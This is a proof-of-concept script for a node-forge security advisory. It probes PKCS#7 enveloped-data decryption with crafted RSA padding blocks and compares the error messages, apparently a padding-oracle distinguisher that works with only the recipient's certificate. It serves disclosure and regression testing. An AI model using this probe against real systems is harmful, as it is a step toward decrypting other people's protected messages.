// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-wvxr-g9gj-rrpp
//
// @notzenco
//
// Regression tests: tests/unit/pkcs7.js.
//
// Run: node tests/pocs/ghsa-wvxr-g9gj-rrpp.js

const crypto = require('node:crypto');
const forge = require(process.argv[2] || '../../lib/index.js');
const { asn1, pki, pkcs7, util } = forge;

// recipient: a 2048-bit key and a self-signed certificate
const { privateKey, publicKey } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048,
  publicKeyEncoding: { type: 'spki', format: 'pem' }, privateKeyEncoding: { type: 'pkcs1', format: 'pem' } });
const key = pki.privateKeyFromPem(privateKey), cert = pki.createCertificate();
cert.publicKey = pki.publicKeyFromPem(publicKey);
cert.validity.notAfter = new Date(Date.now() + 864e5);
const name = [{ name: 'commonName', value: 'recipient' }];
cert.setSubject(name); cert.setIssuer(name); cert.sign(key);

// sender: a normal message with its RSA block, cipher and content replaced; only the certificate is needed
function message(block, cipher, content) {
  const p7 = pkcs7.createEnvelopedData();
  p7.addRecipient(cert); p7.content = util.createBuffer('x'); p7.encrypt();
  p7.recipients[0].encryptedContent.content = crypto.publicEncrypt(
    { key: publicKey, padding: crypto.constants.RSA_NO_PADDING }, block).toString('latin1');
  p7.encryptedContent.algorithm = pki.oids[cipher];
  p7.encryptedContent.content = util.createBuffer(content);
  return asn1.toDer(p7.toAsn1()).getBytes();
}
function receive(der) {
  const p7 = pkcs7.messageFromAsn1(asn1.fromDer(der));
  try { p7.decrypt(p7.findRecipient(cert), key); return 'success'; } catch (e) { return e.message; }
}

// 00 type <nonzero padding> 00 <secret>
const block = (type, secret) => Buffer.concat([Buffer.from([0, type]), Buffer.alloc(253 - secret.length, 0x55), Buffer.from([0]), secret]);
const none = Buffer.alloc(256, 0x55); none[0] = 0; none[1] = 2;
const k32 = Buffer.alloc(32, 7);
for (const [label, b] of [['valid padding, wrong key', block(2, k32)], ['wrong block type', block(1, k32)], ['no zero separator', none]]) {
  console.log(label.padEnd(26), '| 16-byte content:', receive(message(b, 'aes256-CBC', 'A'.repeat(16))).padEnd(29), '| empty DES content:', receive(message(b, 'desCBC', '')));
}
